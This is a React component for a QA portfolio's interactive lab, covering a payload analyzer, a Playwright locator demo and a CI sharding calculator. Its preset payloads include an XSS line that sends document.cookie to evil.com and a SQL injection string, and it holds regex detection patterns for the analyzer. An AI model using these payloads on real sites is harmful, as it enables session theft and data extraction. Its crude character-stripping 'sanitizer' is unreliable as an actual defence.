import React, { useState, useMemo } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { ShieldAlert, Crosshair, Gauge, Copy, Check, AlertTriangle, ShieldCheck } from 'lucide-react';
import { NICO_SPRING } from './NicoMotion';

type LabTab = 'appsec' | 'playwright' | 'roi';

const PAYLOAD_PRESETS = [
  { label: 'DOM XSS (SVG)', value: '"><svg/onload=confirm(document.domain)>' },
  { label: 'Script Tag', value: '<script>fetch("https://evil.com?c="+document.cookie)</script>' },
  { label: 'SQL Injection', value: "' OR 1=1 -- UNION SELECT username, password FROM users" },
  { label: 'Clean Input', value: 'Playwright Automation Q3' },
];

const LOCATOR_PRESETS = [
  { label: "getByRole('button')", key: 'btn-checkout', code: `await page.getByRole('button', { name: 'Complete Order' }).click();` },
  { label: "getByTestId('promo')", key: 'promo-input', code: `await page.getByTestId('promo-input').fill('AUTOMATION_Q3');` },
  { label: "getByText('৳1,420')", key: 'total-price', code: `await expect(page.getByTestId('total-price')).toHaveText('৳1,420');` },
  { label: "getByLabel('Email')", key: 'email-field', code: `await page.getByLabel('Work Email').fill('qa@sqatesting.com');` },
];

export const InteractiveLab: React.FC = () => {
  const [activeTab, setActiveTab] = useState<LabTab>('appsec');

  // Tab 1: AppSec Payload Analyzer
  const [payload, setPayload] = useState(PAYLOAD_PRESETS[0].value);
  const analysis = useMemo(() => {
    const p = payload.toLowerCase();
    const hasScript = /<script|javascript:|onerror=|onload=|<svg/i.test(p);
    const hasSqli = /('\s*or\s+1=1|union\s+select|--\s*$|;\s*drop\s+table)/i.test(p);
    const hasSsti = /(\{\{.*\}\}|\$\{.*\})/i.test(p);

    if (hasScript) {
      return {
        severity: 'CRITICAL',
        vector: 'DOM / Reflected XSS',
        sink: 'element.innerHTML / dangerouslySetInnerHTML',
        csp: "Blocked by script-src 'nonce-...' strict-dynamic",
        sanitized: payload.replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'),
        safe: false,
      };
    }
    if (hasSqli) {
      return {
        severity: 'HIGH',
        vector: 'SQL Injection (CWE-89)',
        sink: 'String-interpolated SQL query',
        csp: 'Mitigated via parameterized prepared statements',
        sanitized: payload.replace(/['";-]/g, ''),
        safe: false,
      };
    }
    if (hasSsti) {
      return {
        severity: 'HIGH',
        vector: 'Template / Expression Injection',
        sink: 'Unescaped template literal / eval()',
        csp: 'Sandboxed template context required',
        sanitized: payload.replace(/[{}]/g, ''),
        safe: false,
      };
    }
    return {
      severity: 'SAFE',
      vector: 'No active exploit signature detected',
      sink: 'Safe for textContent rendering',
      csp: 'Passes OWASP input validation baseline',
      sanitized: payload,
      safe: true,
    };
  }, [payload]);

  // Tab 2: Playwright Locator Playground
  const [selectedLocatorKey, setSelectedLocatorKey] = useState<string>(LOCATOR_PRESETS[0].key);
  const [copiedCode, setCopiedCode] = useState(false);
  const activeLocator = LOCATOR_PRESETS.find((l) => l.key === selectedLocatorKey) || LOCATOR_PRESETS[0];

  const handleCopyCode = () => {
    navigator.clipboard.writeText(activeLocator.code);
    setCopiedCode(true);
    setTimeout(() => setCopiedCode(false), 1800);
  };

  // Tab 3: CI Sharding & QA ROI Calculator
  const [testsCount, setTestsCount] = useState<number>(400);
  const [avgSeconds, setAvgSeconds] = useState<number>(8);
  const [shards, setShards] = useState<number>(8);
  const [deploysPerWeek, setDeploysPerWeek] = useState<number>(12);

  const roi = useMemo(() => {
    const serialMins = (testsCount * avgSeconds) / 60;
    const shardedMins = Math.max(0.8, serialMins / shards);
    const savedPerRunMins = Math.max(0, serialMins - shardedMins);
    const monthlyHoursSaved = (savedPerRunMins * deploysPerWeek * 4) / 60;
    const speedup = (serialMins / shardedMins).toFixed(1);
    return {
      serialMins: serialMins.toFixed(1),
      shardedMins: shardedMins.toFixed(1),
      monthlyHoursSaved: Math.round(monthlyHoursSaved),
      speedup,
    };
  }, [testsCount, avgSeconds, shards, deploysPerWeek]);

  return (
    <section id="lab" className="nico-section cv-auto px-5 sm:px-8 md:px-10 py-10 sm:py-14">
      {/* Header */}
      <div className="flex flex-col sm:flex-row sm:items-end justify-between gap-4 mb-6 sm:mb-8">
        <div className="flex items-start gap-2">
          <h2 className="font-display font-semibold text-4xl sm:text-5xl md:text-[64px] leading-[0.95] text-[#0E0E0E]">
            Live QA Lab
          </h2>
          <span className="font-mono text-xs sm:text-sm font-medium text-[#6B6B6B] mt-1">
            03
          </span>
        </div>

        <p className="text-xs sm:text-sm text-[#6B6B6B] max-w-xs sm:text-right">
          Hands-on engineering workbench: inspect AppSec payloads, test Playwright locators, or model CI sharding ROI.
        </p>
      </div>

      {/* Mode Switcher */}
      <div className="flex flex-wrap items-center gap-2 mb-5">
        <button
          onClick={() => setActiveTab('appsec')}
          className={`inline-flex items-center gap-2 px-4 py-2 rounded-full text-xs sm:text-sm font-medium transition-all cursor-pointer ${
            activeTab === 'appsec'
              ? 'bg-[#0E0E0E] text-white'
              : 'bg-[#F3F3F3] text-[#0E0E0E] hover:bg-[#EAEAEA]'
          }`}
        >
          <ShieldAlert className="w-3.5 h-3.5" />
          <span>OWASP Payload Analyzer</span>
        </button>

        <button
          onClick={() => setActiveTab('playwright')}
          className={`inline-flex items-center gap-2 px-4 py-2 rounded-full text-xs sm:text-sm font-medium transition-all cursor-pointer ${
            activeTab === 'playwright'
              ? 'bg-[#0E0E0E] text-white'
              : 'bg-[#F3F3F3] text-[#0E0E0E] hover:bg-[#EAEAEA]'
          }`}
        >
          <Crosshair className="w-3.5 h-3.5" />
          <span>Playwright Locator Sandbox</span>
        </button>

        <button
          onClick={() => setActiveTab('roi')}
          className={`inline-flex items-center gap-2 px-4 py-2 rounded-full text-xs sm:text-sm font-medium transition-all cursor-pointer ${
            activeTab === 'roi'
              ? 'bg-[#0E0E0E] text-white'
              : 'bg-[#F3F3F3] text-[#0E0E0E] hover:bg-[#EAEAEA]'
          }`}
        >
          <Gauge className="w-3.5 h-3.5" />
          <span>CI Sharding Calculator</span>
        </button>
      </div>

      {/* Workbench Content */}
      <AnimatePresence mode="wait">
        {activeTab === 'appsec' && (
          <motion.div
            key="appsec"
            initial={{ opacity: 0, y: 12 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -10 }}
            transition={NICO_SPRING}
            className="grid grid-cols-1 lg:grid-cols-12 gap-4"
          >
            {/* Left Input */}
            <div className="lg:col-span-6 rounded-[22px] bg-[#F3F3F3] p-5 sm:p-6 flex flex-col justify-between gap-4">
              <div>
                <div className="text-xs font-medium text-[#6B6B6B] mb-2">
                  Test live input against DOM &amp; SQL sinks
                </div>
                <div className="flex flex-wrap gap-1.5 mb-3">
                  {PAYLOAD_PRESETS.map((preset) => (
                    <button
                      key={preset.label}
                      onClick={() => setPayload(preset.value)}
                      className={`px-3 py-1 rounded-full text-[11px] font-medium transition-colors cursor-pointer ${
                        payload === preset.value
                          ? 'bg-[#0E0E0E] text-white'
                          : 'bg-white text-[#0E0E0E] hover:bg-[#FFE36E]'
                      }`}
                    >
                      {preset.label}
                    </button>
                  ))}
                </div>
                <textarea
                  rows={4}
                  value={payload}
                  onChange={(e) => setPayload(e.target.value)}
                  className="w-full rounded-2xl bg-white p-4 font-mono text-xs sm:text-sm text-[#0E0E0E] border border-black/10 focus:outline-none focus:ring-2 focus:ring-[#0E0E0E]"
                  placeholder="Type or paste a payload to analyze..."
                />
              </div>

              <div className="rounded-xl bg-white p-3.5 border border-black/5">
                <div className="text-[11px] font-medium text-[#6B6B6B] mb-1">
                  Sanitized Safe Output (Entity-Encoded)
                </div>
                <div className="font-mono text-xs text-[#0E0E0E] break-all">
                  {analysis.sanitized || '(empty)'}
                </div>
              </div>
            </div>

            {/* Right Dark Diagnostic Card */}
            <div className="lg:col-span-6 rounded-[22px] bg-[#0E0E0E] text-white p-5 sm:p-6 flex flex-col justify-between">
              <div className="flex items-center justify-between gap-2 pb-4 border-b border-white/10">
                <span className="font-mono text-xs text-white/60">Fagun AppSec Heuristic Engine</span>
                <span
                  className={`inline-flex items-center gap-1.5 px-3 py-1 rounded-full text-xs font-semibold ${
                    analysis.safe
                      ? 'bg-[#EAF7EE] text-[#166534]'
                      : 'bg-[#FFB3D1] text-[#0E0E0E]'
                  }`}
                >
                  {analysis.safe ? (
                    <ShieldCheck className="w-3.5 h-3.5" />
                  ) : (
                    <AlertTriangle className="w-3.5 h-3.5" />
                  )}
                  <span>{analysis.severity}</span>
                </span>
              </div>

              <div className="space-y-4 my-6">
                <div>
                  <div className="text-[11px] text-white/50 mb-1">Detected Vector</div>
                  <div className="font-display font-semibold text-xl text-white">
                    {analysis.vector}
                  </div>
                </div>
                <div>
                  <div className="text-[11px] text-white/50 mb-1">Vulnerable Sink Pattern</div>
                  <div className="font-mono text-xs sm:text-sm text-[#FFE36E]">{analysis.sink}</div>
                </div>
                <div>
                  <div className="text-[11px] text-white/50 mb-1">Recommended Defense</div>
                  <div className="text-xs sm:text-sm text-[#CDBBFF]">{analysis.csp}</div>
                </div>
              </div>

              <div className="text-[11px] font-mono text-white/45 pt-3 border-t border-white/10">
                Runs 100% locally in-browser · Zero external requests
              </div>
            </div>
          </motion.div>
        )}

        {activeTab === 'playwright' && (
          <motion.div
            key="playwright"
            initial={{ opacity: 0, y: 12 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -10 }}
            transition={NICO_SPRING}
            className="grid grid-cols-1 lg:grid-cols-12 gap-4"
          >
            {/* Left Interactive DOM Target */}
            <div className="lg:col-span-6 rounded-[22px] bg-[#F3F3F3] p-5 sm:p-6">
              <div className="text-xs font-medium text-[#6B6B6B] mb-3">
                Select a Playwright locator to highlight its live DOM target
              </div>
              <div className="flex flex-wrap gap-1.5 mb-5">
                {LOCATOR_PRESETS.map((loc) => (
                  <button
                    key={loc.key}
                    onClick={() => setSelectedLocatorKey(loc.key)}
                    className={`px-3 py-1.5 rounded-full text-xs font-mono font-medium transition-colors cursor-pointer ${
                      selectedLocatorKey === loc.key
                        ? 'bg-[#0E0E0E] text-white'
                        : 'bg-white text-[#0E0E0E] hover:bg-[#B9DCFF]'
                    }`}
                  >
                    {loc.label}
                  </button>
                ))}
              </div>

              {/* Mini Checkout DOM Card */}
              <div className="rounded-2xl bg-white p-5 border border-black/10 space-y-3">
                <div className="flex items-center justify-between">
                  <span className="font-display font-semibold text-base">Sample Checkout DOM</span>
                  <span
                    className={`px-2.5 py-1 rounded-lg font-mono text-sm font-bold transition-all ${
                      selectedLocatorKey === 'total-price'
                        ? 'bg-[#FFE36E] ring-2 ring-[#0E0E0E] scale-105'
                        : 'bg-[#F3F3F3]'
                    }`}
                  >
                    ৳1,420
                  </span>
                </div>

                <div
                  className={`rounded-xl p-2.5 transition-all ${
                    selectedLocatorKey === 'email-field'
                      ? 'bg-[#CDBBFF]/40 ring-2 ring-[#7C65FF]'
                      : 'bg-[#F9F9F9]'
                  }`}
                >
                  <label className="block text-[11px] text-[#6B6B6B] mb-1">Work Email</label>
                  <input
                    type="text"
                    readOnly
                    value="qa@sqatesting.com"
                    className="w-full bg-white px-3 py-1.5 rounded-lg text-xs border border-black/10"
                  />
                </div>

                <div
                  className={`rounded-xl p-2.5 transition-all ${
                    selectedLocatorKey === 'promo-input'
                      ? 'bg-[#CDBBFF]/40 ring-2 ring-[#7C65FF]'
                      : 'bg-[#F9F9F9]'
                  }`}
                >
                  <label className="block text-[11px] text-[#6B6B6B] mb-1">
                    data-testid=&quot;promo-input&quot;
                  </label>
                  <input
                    type="text"
                    readOnly
                    value="AUTOMATION_Q3"
                    className="w-full bg-white px-3 py-1.5 rounded-lg text-xs font-mono border border-black/10"
                  />
                </div>

                <button
                  type="button"
                  onClick={() => setSelectedLocatorKey('btn-checkout')}
                  className={`w-full py-2.5 rounded-xl text-xs font-semibold transition-all ${
                    selectedLocatorKey === 'btn-checkout'
                      ? 'bg-[#FFE36E] text-[#0E0E0E] ring-2 ring-[#0E0E0E] scale-[1.01]'
                      : 'bg-[#0E0E0E] text-white'
                  }`}
                >
                  Complete Order
                </button>
              </div>
            </div>

            {/* Right Generated Playwright Code */}
            <div className="lg:col-span-6 rounded-[22px] bg-[#0E0E0E] text-white p-5 sm:p-6 flex flex-col justify-between">
              <div>
                <div className="flex items-center justify-between pb-3 mb-4 border-b border-white/10">
                  <span className="font-mono text-xs text-white/60">checkout.spec.ts</span>
                  <button
                    onClick={handleCopyCode}
                    className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-white/10 hover:bg-white/20 text-xs font-medium transition-colors cursor-pointer"
                  >
                    {copiedCode ? <Check className="w-3 h-3 text-[#FFE36E]" /> : <Copy className="w-3 h-3" />}
                    <span>{copiedCode ? 'Copied' : 'Copy snippet'}</span>
                  </button>
                </div>

                <pre className="font-mono text-xs sm:text-sm text-[#B9DCFF] leading-relaxed overflow-x-auto">
                  {`import { test, expect } from '@playwright/test';\n\ntest('resilient locator assertion', async ({ page }) => {\n  await page.goto('/checkout');\n  ${activeLocator.code}\n});`}
                </pre>
              </div>

              <div className="mt-6 rounded-xl bg-white/5 p-3.5 text-xs text-white/75">
                <strong className="text-[#FFE36E]">Matched:</strong> 1 unique DOM node · Zero brittle CSS/XPath selectors.
              </div>
            </div>
          </motion.div>
        )}

        {activeTab === 'roi' && (
          <motion.div
            key="roi"
            initial={{ opacity: 0, y: 12 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -10 }}
            transition={NICO_SPRING}
            className="grid grid-cols-1 lg:grid-cols-12 gap-4"
          >
            {/* Left Sliders */}
            <div className="lg:col-span-6 rounded-[22px] bg-[#F3F3F3] p-5 sm:p-6 space-y-5">
              <div>
                <div className="flex justify-between text-xs font-medium mb-1.5">
                  <span>Total E2E Tests</span>
                  <span className="font-mono font-bold">{testsCount} specs</span>
                </div>
                <input
                  type="range"
                  min={50}
                  max={2000}
                  step={50}
                  value={testsCount}
                  onChange={(e) => setTestsCount(Number(e.target.value))}
                  className="w-full accent-[#0E0E0E]"
                />
              </div>

              <div>
                <div className="flex justify-between text-xs font-medium mb-1.5">
                  <span>Avg Test Duration</span>
                  <span className="font-mono font-bold">{avgSeconds}s</span>
                </div>
                <input
                  type="range"
                  min={2}
                  max={30}
                  step={1}
                  value={avgSeconds}
                  onChange={(e) => setAvgSeconds(Number(e.target.value))}
                  className="w-full accent-[#0E0E0E]"
                />
              </div>

              <div>
                <div className="flex justify-between text-xs font-medium mb-1.5">
                  <span>Playwright CI Shards</span>
                  <span className="font-mono font-bold">{shards}x parallel</span>
                </div>
                <input
                  type="range"
                  min={1}
                  max={16}
                  step={1}
                  value={shards}
                  onChange={(e) => setShards(Number(e.target.value))}
                  className="w-full accent-[#0E0E0E]"
                />
              </div>

              <div>
                <div className="flex justify-between text-xs font-medium mb-1.5">
                  <span>Deployments / Week</span>
                  <span className="font-mono font-bold">{deploysPerWeek} runs</span>
                </div>
                <input
                  type="range"
                  min={2}
                  max={50}
                  step={1}
                  value={deploysPerWeek}
                  onChange={(e) => setDeploysPerWeek(Number(e.target.value))}
                  className="w-full accent-[#0E0E0E]"
                />
              </div>
            </div>

            {/* Right Live Output Bento */}
            <div className="lg:col-span-6 grid grid-cols-1 sm:grid-cols-2 gap-3.5">
              <div className="rounded-[20px] bg-[#FFE36E] p-5 flex flex-col justify-between">
                <div className="text-xs font-medium text-[#0E0E0E]/70">Sharded CI Runtime</div>
                <div className="font-display font-semibold text-4xl sm:text-5xl text-[#0E0E0E] my-3">
                  {roi.shardedMins}m
                </div>
                <div className="text-xs text-[#0E0E0E]/80">
                  Down from <strong>{roi.serialMins}m</strong> serial
                </div>
              </div>

              <div className="rounded-[20px] bg-[#CDBBFF] p-5 flex flex-col justify-between">
                <div className="text-xs font-medium text-[#0E0E0E]/70">CI Speedup</div>
                <div className="font-display font-semibold text-4xl sm:text-5xl text-[#0E0E0E] my-3">
                  {roi.speedup}×
                </div>
                <div className="text-xs text-[#0E0E0E]/80">
                  Across {shards} GitHub Actions runners
                </div>
              </div>

              <div className="sm:col-span-2 rounded-[20px] bg-[#0E0E0E] text-white p-5 flex items-center justify-between gap-4">
                <div>
                  <div className="text-xs text-white/60">Engineering Time Reclaimed</div>
                  <div className="font-display font-semibold text-3xl sm:text-4xl text-[#FFE36E] mt-1">
                    {roi.monthlyHoursSaved} hrs / month
                  </div>
                </div>
                <span className="px-3 py-1.5 rounded-full bg-white/10 text-xs font-mono text-[#B9DCFF]">
                  {deploysPerWeek * 4} CI runs/mo
                </span>
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>
    </section>
  );
};
